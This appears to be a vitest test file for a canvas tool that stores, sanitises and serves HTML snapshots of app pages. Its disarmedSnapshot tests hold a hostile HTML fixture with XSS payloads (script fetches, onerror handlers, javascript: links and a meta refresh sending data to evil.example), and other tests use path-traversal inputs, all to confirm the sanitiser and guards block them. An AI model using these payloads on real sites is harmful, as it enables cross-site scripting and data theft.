import fs from 'node:fs/promises';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { type ReaderScript, readerScript } from './snapshotPage.ts';
import { disarmedSnapshot, SnapshotFiles, serveSnapshot, snapshotCsp, snapshotKey, snapshotsOn } from './snapshots.ts';

let root: string;
let clock: number;
let files: SnapshotFiles;

const upload = (html: string, page = '/shop', width = 1280) => ({ page, width, html, scrollY: 0 });

beforeEach(async () => {
  root = await fs.mkdtemp(path.join(os.tmpdir(), 'canvas-snapshots-'));
  clock = 1000;
  files = new SnapshotFiles(root, { on: true, now: () => clock++ });
});

afterEach(() => fs.rm(root, { recursive: true, force: true }));

describe('SnapshotFiles', () => {
  it('keeps one per page and width in .canvas/snapshots, out of git, replacing the last', async () => {
    expect(await files.list()).toEqual([]);
    const first = await files.write(upload('<p>one</p>'));
    const again = await files.write(upload('<p>two</p>', '/shop#reviews'));
    expect(again).toEqual({ id: first.id, page: '/shop', width: 1280, takenAt: 1001, scrollY: 0, size: 10 });
    expect(again.id).toBe(snapshotKey('/shop', 1280));
    expect(await files.read(again.id)).toBe('<p>two</p>');
    const mobile = await files.write(upload('<p>small</p>', '/shop', 390));
    expect(mobile.id).not.toBe(again.id);
    expect(await files.list()).toEqual([mobile, again]);
    expect(await fs.readFile(path.join(root, '.canvas/.gitignore'), 'utf8')).toMatch(/^snapshots\/$/m);
  });

  const picture = (data: string) => `<h1>Shop</h1><img src="data:image/webp;base64,${data}" width="9">`;

  it('keeps a picture drawn sharper for zoom when a plain copy of the unchanged page comes', async () => {
    const soft = await files.write(upload(picture('c29mdA==')));
    await files.write({ ...upload(picture('c2hhcnBlcg==')), sharp: true });
    const again = await files.write(upload(picture('c29mdA==')));
    expect(await files.read(soft.id)).toBe(picture('c2hhcnBlcg=='));
    expect(again.takenAt).toBeGreaterThan(soft.takenAt);
    // And still once a sharper step has replaced the sharp one, and after the canvas starts again.
    await files.write({ ...upload(picture('c2hhcnBlc3Q=')), sharp: true });
    const restarted = new SnapshotFiles(root, { on: true, now: () => clock++ });
    await restarted.write(upload(picture('c29mdA==')));
    expect(await restarted.read(soft.id)).toBe(picture('c2hhcnBlc3Q='));
  });

  it('says which kept copy is drawn for a zoom, so the board can tell when a plain one replaces it', async () => {
    const plain = await files.write(upload(picture('c29mdA==')));
    expect(plain.sharp).toBeUndefined();
    const sharper = await files.write({ ...upload(picture('c2hhcnA=')), sharp: true });
    const kept = await files.write(upload(picture('c29mdA==')));
    expect([sharper.sharp, kept.sharp, (await files.list())[0].sharp]).toEqual([true, true, true]);
    const changed = await files.write(upload(picture('bmV3')));
    expect([changed.sharp, (await files.list())[0].sharp]).toEqual([undefined, undefined]);
    // A sharp one of a page that changed is still drawn for the zoom, and still says so after a restart.
    await files.write({ ...upload(picture('c2hhcnA=').replace('Shop', 'Sale')), sharp: true });
    const restarted = new SnapshotFiles(root, { on: true, now: () => clock++ });
    expect((await restarted.list())[0].sharp).toBe(true);
  });

  it('takes a plain copy of a page that changed, in its words or its pictures, over the sharp one', async () => {
    const soft = await files.write(upload(picture('c29mdA==')));
    for (const changed of [picture('bmV3'), picture('c29mdA==').replace('Shop', 'Sale')]) {
      await files.write(upload(picture('c29mdA==')));
      await files.write({ ...upload(picture('c2hhcnA=')), sharp: true });
      await files.write(upload(changed));
      expect(await files.read(soft.id)).toBe(changed);
    }
  });

  it('keeps no sharp one from a page that isn’t the plain one’s, so a later plain copy takes its place', async () => {
    const soft = await files.write(upload(picture('c29mdA==')));
    await files.write({ ...upload(picture('c2hhcnA=').replace('Shop', 'Sale')), sharp: true });
    await files.write(upload(picture('c29mdA==')));
    expect(await files.read(soft.id)).toBe(picture('c29mdA=='));
  });

  it('says how large each page is, in bytes, for a board that opens it again', async () => {
    await files.write(upload('<p>é</p>'));
    const restarted = new SnapshotFiles(root, { on: true });
    expect((await restarted.list()).map((s) => s.size)).toEqual([9]);
  });

  it('keeps a hash route apart from the page it is on, but not an anchor', async () => {
    const orders = await files.write(upload('<p>orders</p>', '/#/orders'));
    const settings = await files.write(upload('<p>settings</p>', '/#/settings'));
    expect(settings.id).not.toBe(orders.id);
    expect(settings.page).toBe('/#/settings');
    expect(await files.read(orders.id)).toBe('<p>orders</p>');
    expect((await files.lastSeen('/#/orders', 1280))?.html).toBe('<p>orders</p>');
    expect(await files.lastSeen('/', 1280)).toBeNull();
    const again = await files.write(upload('<p>orders 2</p>', '/#/orders'));
    expect(again.id).toBe(orders.id);
  });

  it('gives what a page last showed, at its width or else at the newest one', async () => {
    await files.write(upload('<p>wide</p>', '/shop', 1280));
    await files.write(upload('<p>small</p>', '/shop', 390));
    expect((await files.lastSeen('/shop#top', 1280))?.html).toBe('<p>wide</p>');
    expect((await files.lastSeen('/shop', 390))?.html).toBe('<p>small</p>');
    // No snapshot at this width: the newest of the page.
    expect((await files.lastSeen('/shop', 768))?.html).toBe('<p>small</p>');
    expect(await files.lastSeen('/other', 1280)).toBeNull();
    expect(await new SnapshotFiles(root, { on: false }).lastSeen('/shop', 1280)).toBeNull();
  });

  it('gives the fonts a page has and doesn’t use to what is made of it, and to nobody else', async () => {
    const faces = '@font-face { font-family: Inter; src: url("/b.woff2"); }';
    const kept = await files.write({ ...upload('<p>x</p>', '/shop'), faces });
    expect(kept).not.toHaveProperty('faces');
    expect((await files.lastSeen('/shop', 1280))?.faces).toBe(faces);
    expect(JSON.stringify(await files.list())).not.toContain('font-face');
    // Another canvas on the project reads it too.
    expect((await new SnapshotFiles(root, { on: true }).lastSeen('/shop', 1280))?.faces).toBe(faces);
    await files.write(upload('<p>y</p>', '/shop'));
    expect(await files.lastSeen('/shop', 1280)).not.toHaveProperty('faces');
  });

  it('names its files after a hash, whatever the page', async () => {
    const odd = await files.write(upload('<p>x</p>', '/../../board.json?a=b'));
    expect(odd.id).toMatch(/^s[0-9a-f]{32}$/);
    await expect(files.read('../board')).rejects.toThrow();
  });

  it("keeps none on a canvas that doesn't keep them", async () => {
    await files.write(upload('<p>left from before</p>'));
    const off = new SnapshotFiles(root, { on: false });
    await expect(off.write(upload('<p>x</p>'))).rejects.toThrow(/no snapshots/);
    // Nor does it show what an earlier canvas kept.
    expect(await off.list()).toEqual([]);
    expect(await off.read(snapshotKey('/shop', 1280))).toBeNull();
  });

  it("passes over notes that are damaged, or don't match their name", async () => {
    const kept = await files.write(upload('<p>one</p>'));
    const dir = path.join(root, '.canvas/snapshots');
    await fs.writeFile(path.join(dir, 'sbad.json'), 'not json');
    const other = { ...kept, id: 'sother' };
    await fs.writeFile(path.join(dir, 'sother.json'), JSON.stringify(other));
    expect((await files.list()).map((s) => s.id)).toEqual([kept.id]);
  });

  it("won't read through a link", async () => {
    await fs.writeFile(path.join(root, 'secret.html'), 'secret');
    await fs.mkdir(path.join(root, '.canvas/snapshots'), { recursive: true });
    await fs.symlink(path.join(root, 'secret.html'), path.join(root, '.canvas/snapshots/s1.html'));
    expect(await files.read('s1')).toBeNull();
  });

  it('lets the oldest go when they would take too much room, never the one just taken', async () => {
    const small = new SnapshotFiles(root, { on: true, now: () => clock++, maxTotal: 25 });
    const old = await small.write(upload('x'.repeat(10), '/old'));
    const mid = await small.write(upload('x'.repeat(10), '/mid'));
    const next = await small.write(upload('x'.repeat(10), '/new'));
    expect((await small.list()).map((s) => s.id)).toEqual([next.id, mid.id]);
    expect(await small.read(old.id)).toBeNull();
    const huge = await small.write(upload('x'.repeat(100), '/huge'));
    expect((await small.list()).map((s) => s.id)).toEqual([huge.id]);
  });

  it("refuses to replace a snapshot while the app isn't answering: what a page shows then is its broken state", async () => {
    let up = true;
    const guarded = new SnapshotFiles(root, { on: true, now: () => clock++, appUp: async () => up });
    const good = await guarded.write(upload('<h1>Good</h1>'));
    up = false;
    await expect(guarded.write(upload('<h1>Network error</h1>'))).rejects.toThrow(/isn't running/);
    expect(await guarded.read(good.id)).toBe('<h1>Good</h1>');
  });

  describe('by the status the proxy last served the page with', () => {
    let served: Record<string, number>;
    let guarded: SnapshotFiles;
    beforeEach(() => {
      served = {};
      guarded = new SnapshotFiles(root, { on: true, now: () => clock++, pageStatus: (p) => served[p] ?? null });
    });

    it('never keeps a page served with a server error, over a good one or not', async () => {
      served['/broken'] = 500;
      await expect(guarded.write(upload('<h1>Internal Server Error</h1>', '/broken'))).rejects.toThrow(/error/);
      const good = await guarded.write(upload('<h1>Good</h1>', '/shop?tab=2#top'));
      served['/shop?tab=2'] = 503;
      await expect(guarded.write(upload('<h1>Unavailable</h1>', '/shop?tab=2'))).rejects.toThrow(/error/);
      expect(await guarded.read(good.id)).toBe('<h1>Good</h1>');
    });

    it('keeps a page the app answers with a 4xx, a designed not-found page, unless it would replace a good one', async () => {
      served['/nope'] = 404;
      const designed = await guarded.write(upload('<h1>Lost? Here is the way home</h1>', '/nope'));
      expect(designed.status).toBe(404);
      expect(await guarded.write(upload('<h1>Lost, restyled</h1>', '/nope'))).toMatchObject({ status: 404 });
      served['/dashboard'] = 200;
      const good = await guarded.write(upload('<h1>Dashboard</h1>', '/dashboard'));
      served['/dashboard'] = 401;
      await expect(guarded.write(upload('<h1>Please sign in</h1>', '/dashboard'))).rejects.toThrow(/good/);
      expect(await guarded.read(good.id)).toBe('<h1>Dashboard</h1>');
      expect((await new SnapshotFiles(root, { on: true }).list()).find((i) => i.id === designed.id)?.status).toBe(404);
    });

    it('keeps a page whose own requests failed (424) only where there is no good snapshot of it, and a good one then replaces it', async () => {
      const banner = await guarded.write({ ...upload('<h1>Could not load</h1>', '/orders'), status: 424 });
      expect(banner.status).toBe(424);
      const good = await guarded.write(upload('<h1>Orders: 3</h1>', '/orders'));
      expect(good.status).toBeUndefined();
      await expect(guarded.write({ ...upload('<h1>Could not load</h1>', '/orders'), status: 424 })).rejects.toThrow(
        /good/,
      );
      expect(await guarded.read(good.id)).toBe('<h1>Orders: 3</h1>');
    });

    it('judges a page by the status its own screen loaded it with too, the worse of that and the last served', async () => {
      served['/dashboard'] = 200;
      const good = await guarded.write(upload('<h1>Dashboard</h1>', '/dashboard'));
      // Another screen's later load of the page answered 200; this one's, whose snapshot was held, got a 401.
      await expect(guarded.write({ ...upload('<h1>Please sign in</h1>', '/dashboard'), status: 401 })).rejects.toThrow(
        /good/,
      );
      await expect(guarded.write({ ...upload('<h1>Down</h1>', '/dashboard'), status: 502 })).rejects.toThrow(/error/);
      expect(await guarded.read(good.id)).toBe('<h1>Dashboard</h1>');
      expect(await guarded.write({ ...upload('<h1>Lost</h1>', '/gone'), status: 404 })).toMatchObject({ status: 404 });
    });

    it("never lets a screen's own say-so beat a worse status the proxy served the page with", async () => {
      served['/dashboard'] = 200;
      const good = await guarded.write(upload('<h1>Dashboard</h1>', '/dashboard'));
      served['/dashboard'] = 401;
      await expect(guarded.write({ ...upload('<h1>Sign in</h1>', '/dashboard'), status: 200 })).rejects.toThrow(/good/);
      served['/dashboard'] = 503;
      await expect(guarded.write({ ...upload('<h1>Down</h1>', '/dashboard'), status: 200 })).rejects.toThrow(/error/);
      expect(await guarded.read(good.id)).toBe('<h1>Dashboard</h1>');
    });

    it("keeps a page it hasn't seen served, as after a navigation in the page", async () => {
      expect(await guarded.write(upload('<h1>Orders</h1>', '/app/orders'))).not.toHaveProperty('status');
    });
  });

  it('keeps no more than so many, the oldest going first', async () => {
    const few = new SnapshotFiles(root, { on: true, now: () => clock++, maxCount: 3 });
    const made = [];
    for (const p of ['/a', '/b', '/c', '/d', '/e']) made.push(await few.write(upload('<p>x</p>', p)));
    expect((await few.list()).map((s) => s.page)).toEqual(['/e', '/d', '/c']);
    expect(await few.read(made[0].id)).toBeNull();
    // On disk too, counted by its files, not by its notes.
    const names = await fs.readdir(path.join(root, '.canvas/snapshots'));
    expect(names.filter((n) => n.endsWith('.html'))).toHaveLength(3);
  });

  it('counts and removes a snapshot whose notes are damaged or missing', async () => {
    const dir = path.join(root, '.canvas/snapshots');
    await fs.mkdir(dir, { recursive: true });
    await fs.writeFile(path.join(dir, 'sdamaged.html'), 'x'.repeat(30));
    await fs.writeFile(path.join(dir, 'sdamaged.json'), 'not json');
    await fs.writeFile(path.join(dir, 'snonotes.html'), 'x'.repeat(30));
    const fresh = new SnapshotFiles(root, { on: true, now: () => clock++ });
    await fresh.write(upload('<p>x</p>'));
    const names = await fs.readdir(dir);
    expect(names.filter((n) => n.startsWith('sdamaged') || n.startsWith('snonotes'))).toEqual([]);
  });

  it('prunes those no screen on the board would show', async () => {
    const kept = await files.write(upload('<p>a</p>', '/'));
    const gone = await files.write(upload('<p>b</p>', '/gone'));
    await files.prune(snapshotsOn({ frames: [{ id: 'f1', path: '/#top', device: 'Laptop' }] }) ?? new Set());
    expect((await files.list()).map((s) => s.id)).toEqual([kept.id]);
    expect(await files.read(gone.id)).toBeNull();
  });
});

describe('SnapshotFiles beside another canvas, or someone deleting by hand', () => {
  const htmlOnDisk = async () =>
    (await fs.readdir(path.join(root, '.canvas/snapshots'))).filter((n) => n.endsWith('.html')).length;

  it('holds the cap with two canvases on one project', async () => {
    const a = new SnapshotFiles(root, { on: true, now: () => clock++, maxCount: 3 });
    const b = new SnapshotFiles(root, { on: true, now: () => clock++, maxCount: 3 });
    await a.list();
    await b.list();
    for (const p of ['/a', '/b', '/c']) await a.write(upload(`<p>${p}</p>`, p));
    for (const p of ['/d', '/e', '/f']) await b.write(upload(`<p>${p}</p>`, p));
    expect(await htmlOnDisk()).toBe(3);
    expect((await a.list()).map((i) => i.page)).toEqual(['/f', '/e', '/d']);
  });

  it('stops listing one whose files were deleted by hand, and its notes go too', async () => {
    const one = await files.write(upload('<p>one</p>', '/one'));
    const two = await files.write(upload('<p>two</p>', '/two'));
    await fs.rm(path.join(root, '.canvas/snapshots', `${one.id}.html`));
    expect((await files.list()).map((i) => i.id)).toEqual([two.id]);
    await expect(fs.access(path.join(root, '.canvas/snapshots', `${one.id}.json`))).rejects.toThrow();
  });

  it('prunes nothing on a canvas that keeps none', async () => {
    const kept = await files.write(upload('<p>one</p>'));
    await new SnapshotFiles(root, { on: false }).prune(new Set());
    expect(await files.read(kept.id)).toBe('<p>one</p>');
  });
});

describe('snapshotCsp', () => {
  const directive = (csp: string, name: string) => csp.split('; ').find((d) => d.startsWith(`${name} `)) ?? '';

  it("lets a snapshot's look come from the app and Google Fonts, as a draft's may, and from nowhere else", () => {
    const csp = snapshotCsp('http://localhost:4401');
    expect(directive(csp, 'style-src')).toBe(
      "style-src 'unsafe-inline' http://localhost:4401 https://fonts.googleapis.com",
    );
    expect(directive(csp, 'font-src')).toBe('font-src data: http://localhost:4401 https://fonts.gstatic.com');
    expect(directive(csp, 'img-src')).toBe('img-src data: http://localhost:4401');
    expect(directive(csp, 'default-src')).toBe("default-src 'none'");
    expect(directive(csp, 'connect-src')).toBe('');
    expect(directive(csp, 'script-src')).toBe("script-src 'none'");
  });

  it('allows the inspector that reads by its hash alone, in a sandbox that gives the page an origin of its own', () => {
    const csp = snapshotCsp('http://localhost:4401', "'sha256-abc='");
    expect(directive(csp, 'script-src')).toBe("script-src 'sha256-abc='");
    expect(csp).not.toMatch(/unsafe-inline'? *;? *$|nonce|script-src[^;]*unsafe/);
    expect(csp.split('; ')).toContain('sandbox allow-scripts');
    expect(csp).not.toContain('allow-same-origin');
  });
});

describe('snapshotsOn', () => {
  it('reads what a saved board would show, and nothing from no board', () => {
    const board = { frames: [{ path: '/a', device: 'Mobile' }, { path: 3 }, null] };
    expect(snapshotsOn(board)).toEqual(new Set([snapshotKey('/a', 390)]));
    expect(snapshotsOn(null)).toBeNull();
    expect(snapshotsOn({ frames: 'no' })).toBeNull();
  });
});

describe('disarmedSnapshot', () => {
  const hostile = `<!doctype html><html><head>
    <base href="https://evil.example/">
    <meta http-equiv="refresh" content="0;url=https://evil.example/?leak">
    <link rel="prerender" href="https://evil.example/">
    <script>fetch('https://evil.example')</script></head>
    <body onload="steal()"><img src="x" onerror="steal()">
    <a href="javascript:steal()">js</a><a href="https://evil.example/">out</a>
    <svg><a xlink:href="https://evil.example/"><text>svg</text></a><animate attributeName="href" to="javascript:steal()"/></svg>
    <iframe srcdoc="<script>steal()</script>"></iframe>
    <form action="https://evil.example/"><button formaction="javascript:steal()">go</button></form>
    <template shadowrootmode="open"><script>steal()</script><img onerror="steal()"></template>
    </body></html>`;

  it('leaves nothing in it that runs, navigates or fetches by itself, and no link that goes anywhere', () => {
    const out = disarmedSnapshot(hostile);
    // What's turned off is kept, renamed, as an attribute nothing reads.
    const live = out.replace(/ (xlink:)?data-off-[\w-]+="[^"]*"/g, '');
    expect(live).not.toMatch(/<script|onload=|onerror=|javascript:|http-equiv=|prerender|<iframe|srcdoc/i);
    expect(live).not.toMatch(/<(a|base|area)[^>]* href=/);
    expect(out).toContain('<a data-off-href="https://evil.example/">out</a>');
  });

  it('shows a page too deep to check as a notice, not as itself, and calls it a snapshot', () => {
    const out = disarmedSnapshot('<div>'.repeat(50_000));
    expect(out).toContain('This snapshot couldn’t be shown');
  });

  it('takes out <noscript>, which the parser reads as text but a frame without scripts reads as markup', () => {
    const out = disarmedSnapshot(
      '<p>a</p><noscript><img src=x onerror=alert(1)><meta http-equiv=refresh content=0></noscript>',
    );
    expect(out).not.toMatch(/noscript|onerror|refresh/);
  });
});

describe('serveSnapshot', () => {
  let server: http.Server;
  let base: string;

  beforeEach(async () => {
    server = http.createServer((req, res) => void serveSnapshot(files, req.url ?? '/', res, 'http://localhost:4401'));
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  });

  afterEach(() => new Promise<void>((resolve) => server.close(() => resolve())));

  it('serves a snapshot disarmed, under a policy that lets nothing run', async () => {
    const { id } = await files.write(upload('<p onclick="x()">hi</p><script>1</script>'));
    const res = await fetch(`${base}/__canvas-snapshot/${id}?v=1`);
    expect(res.status).toBe(200);
    const csp = res.headers.get('content-security-policy') ?? '';
    expect(csp).toBe(snapshotCsp('http://localhost:4401'));
    expect(csp).toContain("script-src 'none'");
    expect(csp).toMatch(/(^|; )sandbox($|;)/);
    const body = await res.text();
    expect(body).toContain('<p>hi</p>');
    expect(body).not.toMatch(/<script|onclick/);
  });

  it('serves a snapshot to a board that can inspect it with the inspector as its one script', async () => {
    const script = readerScript('window.__r=1;') as ReaderScript;
    const inspector = { script, board: 'http://localhost:4410' };
    const reading = http.createServer(
      (req, res) => void serveSnapshot(files, req.url ?? '/', res, 'http://localhost:4401', inspector),
    );
    await new Promise<void>((resolve) => reading.listen(0, '127.0.0.1', resolve));
    try {
      const { id } = await files.write(upload('<p onclick="x()">hi</p><script>1</script>'));
      const res = await fetch(`http://127.0.0.1:${(reading.address() as AddressInfo).port}/__canvas-snapshot/${id}`);
      expect(res.headers.get('content-security-policy')).toBe(
        snapshotCsp('http://localhost:4401', inspector.script.hash),
      );
      const body = await res.text();
      expect(body.match(/<script[^>]*>[^<]*<\/script>/g)).toEqual([
        `<script data-canvas-board="${inspector.board}" data-canvas-snapshot="">${script.code}</script>`,
      ]);
      expect(res.headers.get('content-security-policy')).toContain(`script-src ${script.hash};`);
      expect(body).not.toContain('onclick');
    } finally {
      await new Promise<void>((resolve) => reading.close(() => resolve()));
    }
  });

  it("says there's none for a screen without one, or an address that isn't a screen's", async () => {
    expect((await fetch(`${base}/__canvas-snapshot/nope`)).status).toBe(404);
    expect((await fetch(`${base}/__canvas-snapshot/..%2Fboard`)).status).toBe(404);
  });
});
